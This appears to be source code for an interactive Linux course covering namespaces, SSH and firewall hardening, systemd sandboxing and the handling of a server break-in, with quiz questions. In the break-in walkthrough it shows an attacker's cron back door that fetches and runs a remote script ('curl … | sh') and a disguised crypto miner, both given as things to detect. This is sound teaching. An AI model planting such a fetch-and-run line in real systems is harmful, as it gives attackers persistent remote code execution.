table(["Namespace","Isolates","Try it"],["pid","process numbers","<code>unshare -pf --mount-proc bash</code>"],["net","cards, routes, ports, firewall","<code>ip netns add test</code>"],["mnt","mounted file systems","<code>unshare -m</code>"],["uts","host name","<code>unshare -u</code>"],["ipc","shared memory, queues","<code>unshare -i</code>"],["user","user numbers: root inside, nobody outside","<code>unshare -Ur id</code>"],["cgroup","the view of /sys/fs/cgroup","<code>unshare -C</code>"],["time","time since the start","<code>unshare -T</code>"]),
cards(["Look inside","teal","<code>lsns</code> lists all namespaces","<code>nsenter -t PID -n ss -tlnp</code>: the network of a container, with the server's tools","<code>systemd-cgtop</code>: who uses how much?"],["The user namespace","violet","Root inside is a normal user outside","That's how containers run without root (Podman, rootless Docker)"],["Is it secure?","red","Fewer rights with seccomp, capabilities and AppArmor","For foreign code, a separate kernel: gVisor, Kata, Firecracker"])
);
ask("kernel","A container's process has PID 1 inside. What does ps on the host show?",["Also PID 1","Another, normal number: it's the same process in a different numbering","Nothing","An error"],1,"The pid namespace only changes the view from inside.");
ask("kernel","A service is limited to CPUQuota=50%. Responses sometimes take 100 ms longer, while the server is idle. Where do you look?",["df -h","cpu.stat of its cgroup: nr_throttled","/etc/fstab","dmesg for disk errors"],1,"Once the budget of a period is used up, all its threads wait until the next one.");

mod("isolate","perm",{id:"secure",title:"Security: hardening and a break-in",short:"Security",blurb:"Closing doors, locking in services, and what to do when somebody was there.",
lede:"A fresh server on the internet gets its first foreign login attempts within <b>minutes</b>. That's normal and no reason to panic. What matters are three things: few open doors, small rooms behind them, and noticing when somebody's inside.",
tags:["hardening","sandbox","auditd","incident"],
analogy:{icon:"🏠",t:"The house",p:"You lock the front door (SSH keys). You don't leave windows open that nobody needs (ports). The cleaner gets the key to one room, not to the safe (services). And a camera in the hallway tells you afterwards who was there (logs on another machine)."},
remember:["What isn't running can't be attacked.","Updates close more holes than any special tool.","A server that was broken into is rebuilt, not cleaned."],
traps:["Deleting the attacker's file and carrying on: there's nearly always a second back door.","Logs that lie only on the server itself are changed by the attacker."],
qc:[{q:"What do you do first when a server was clearly broken into?",o:["Restart it","Cut it off from the network and take a snapshot of the disk","Delete the files","Change the password and carry on"],a:1,e:"Stop the damage without destroying the traces."},{q:"Why send logs to another machine?",o:["For space only","Because an attacker with root can change the local ones","It's faster","It's required for SSH"],a:1,e:"What's already somewhere else can't be changed any more."}]},`
Hardening: Switching off and locking everything that isn't needed.
Attack surface: Everything an attacker could reach: open ports, programs, accounts.
Sandbox: A service sees and may do only what it needs.
Rootkit: Malware that hides itself from you, for example by changing ps and ls.
Audit log: The kernel's record of who opened or changed which file.
Persistence: Something the attacker leaves behind to get back in.`,
{h:"Watch it happen"},
anim("The first hour of a new server","Closing door after door",`
box i 0,1.4,2.4 Internet | robots | r
box a 4,0.1,3.4 22 SSH | password allowed | r
box b 4,1.3,3.4 3306 MySQL | open to everyone | r
box c 4,2.5,3.4 443 shop | open | t
box s 9,1.3,2.9 Server | updates: 41 | g
note n 0,3.9,11.9 Newly rented, just started | | x
# It doesn't take long | Robots try out all addresses, all day long.
$ journalctl -u ssh | grep -c "Failed password"
~ 1843
i>a*4 root / 123456 | r
i>b | r
n: | g | | Not personal. They do it with everybody
# 1 Updates | Most break-ins use holes that have been closed for a long time.
$ sudo apt update && sudo apt upgrade -y
s: up to date | t
# 2 Only keys | Then guessing is pointless. Test it in a second window before closing the first one!
$ cat /etc/ssh/sshd_config.d/10-hardening.conf
~ PasswordAuthentication no
~ PermitRootLogin no
$ sudo sshd -t && sudo systemctl reload ssh
a: keys only | t
i/a 123456
# 3 What's listening? | Everything you don't need: away. What only you need: only on 127.0.0.1.
$ sudo ss -tlnp
b: 127.0.0.1 only | t
i/b
# 4 Firewall | Everything closed, except for what's on the list. <b>First</b> allow SSH, then switch on.
$ sudo ufw default deny incoming && sudo ufw allow OpenSSH && sudo ufw allow 443/tcp
$ sudo ufw enable
i>c | t
n: | t | | One door for everyone, one for admins, the rest is wall
`),
anim("Lock in the service","The sandbox in systemd",`
box a 0,1.2,2.6 shop | hacked | r
box h 5,0.1,3 /home | SSH keys | x
box e 5,1.3,3 /etc, /usr | settings, programs | x
box t 5,2.5,3 /tmp | of all programs | x
box d 0,2.6,2.6 /var/lib/shop | its own data | x
box r 8.9,0.7,3 Become root | sudo, setuid | x
box k 8.9,1.9,3 Kernel | modules, settings | x
note n 0,3.9,11.9 Suppose there's a hole in the shop. How far does the attacker get? | | x
# Without protection | Everything that user may do, and plenty of tools to become more.
a>h | r
h: read | r
a>t | r
t: read | r
e: readable | g
n: | r | | The whole house is open, only the safe is locked
# Five lines | They go into the service file. The shop itself doesn't have to be changed.
$ sudo systemctl edit shop
~ [Service]
~ ProtectSystem=strict
~ ProtectHome=yes
~ PrivateTmp=yes
~ NoNewPrivileges=yes
~ StateDirectory=shop
!a
# Now again | /home is closed for it. The system is read-only. It has a /tmp of its own.
a/h
h: closed | t
e: read-only | t
t: its own, empty one | t
r: never possible | t
k: . | g
# What it needs still works | StateDirectory is the one place where it may write.
a>d | t
d: writable | t
# How good is it? | systemd gives marks: 0 is very closed, 10 is wide open.
$ systemd-analyze security shop
~ → Overall exposure level for shop.service: 8.3 EXPOSED
n: | g | | Without these lines: 9.2 UNSAFE. The big holes are closed, but there's more to do
# Closer still | Take away kernel settings, kinds of network and system calls too. One after the other, and test each time.
~ ProtectKernelTunables=yes
~ ProtectKernelModules=yes
~ ProtectControlGroups=yes
~ RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX
~ SystemCallFilter=@system-service
~ CapabilityBoundingSet=
~ → Overall exposure level for shop.service: 3.5 OK
k: protected | t
n: | t | | The hole is still there. But it only leads to an empty cellar
`),
anim("Somebody's been here","A break-in, from suspicion to rebuild",`
box s 0,0.3,3 web-1 | processor 100% | r
box p 4.4,0.3,3.2 kworkerds | /tmp/.x/kworkerds | x
box c 8.6,0.3,3.3 Comes back by | – | x
disk d 0,2,3 Snapshot | – | x
box l 4.4,2,3.2 Logs elsewhere | CloudWatch | v
box n2 8.6,2,3.3 web-2 | – | x
note n 0,3.6,11.9 The monitoring reports: 100% processor since 03:12 | | x
# What's running there? | The name looks like a kernel thread. But real ones are in square brackets and have no file.
$ ps aux --sort=-%cpu | head -2
~ www-data 6612 798 0.4 … /tmp/.x/kworkerds -o pool.example:3333
$ ls -l /proc/6612/exe
~ /proc/6612/exe -> /tmp/.x/kworkerds (deleted)
p: a crypto miner | r
n: | r | | A program from /tmp, its file already deleted: clear case
# Don't kill it yet | First cut off the network, then save the evidence. If you switch off, you lose everything in memory.
$ aws ec2 modify-instance-attribute --instance-id i-0aaa --groups sg-isolated
s: cut off | g
s>d | v
d: with all traces | t
# How did they get in? | The logs on the <b>other</b> machine are still honest.
$ grep 03:1 access.log
~ 03:11:58 "POST /upload.php HTTP/1.1" 200
l: /upload.php at 03:11 | g
n: | g | | An upload that let in programs instead of pictures
# How do they come back? | Attackers leave a back door. The usual places:
$ crontab -u www-data -l; ls /etc/cron.d /etc/systemd/system ~/.ssh
~ */5 * * * * curl -s http://203.0.113.66/x | sh
c: cron, every 5 minutes | r
c>p | r
n: | r | | If you'd only killed the process, it would be back at 03:20
# Not cleaning, but rebuilding | If they were root, you can't trust any program any more, not even ps.
n2: new, updated | t
s: switched off | x
n: | t | | New server, hole closed, data from before 03:11
# And all keys | Everything that lay on the server is known: passwords, API keys, its IAM role. <b>Change them all.</b>
!n2
n: | g | | Then write down what you learned, without looking for a guilty person
`),
code("A look around: who was here?","bash",`last -ai | head; lastb | head             # successful and failed logins
w                                          # who's logged in right now
journalctl _COMM=sudo --since yesterday    # who became root?

awk -F: '$3==0' /etc/passwd                # only root should be here
find / -xdev -perm -4000 -type f           # setuid programs: anything new?
find /etc /usr/bin -mtime -2 -type f       # changed in the last 2 days

dpkg --verify                              # Debian: do the files match the package?
rpm -Va                                    # Red Hat: the same
ls -l /proc/*/exe 2>/dev/null | grep deleted`),
cards(["Every server","teal","Updates by themselves","Keys instead of passwords","A firewall that lets only two ports through","Logs to another place"],["Watch important files","blue","<code>auditctl -w /etc/shadow -p wa -k shadow</code>","<code>ausearch -k shadow</code>: who was it?","AIDE compares all files with a saved state"],["Measure yourself","gold","CIS Benchmarks: long lists for each distribution","<code>lynis audit system</code> gives hints","Amazon Inspector looks for known holes"])
);
ask("fs","Which setting closes /home for a systemd service?",["PrivateTmp=yes","ProtectHome=yes","Restart=always","User=root"],1,"The service gets its own view of the file system, in which /home can't be opened, whatever the file rights say.");
ask("proc","ls -l /proc/6612/exe shows \"/tmp/.x/kworkerds (deleted)\". Why is that suspicious?",["It isn't","A program is running from /tmp whose file was deleted to hide it","The process is a zombie","The disk is full"],1,"Real programs live in /usr/bin or /opt, and their files are still there (except right after an update).");
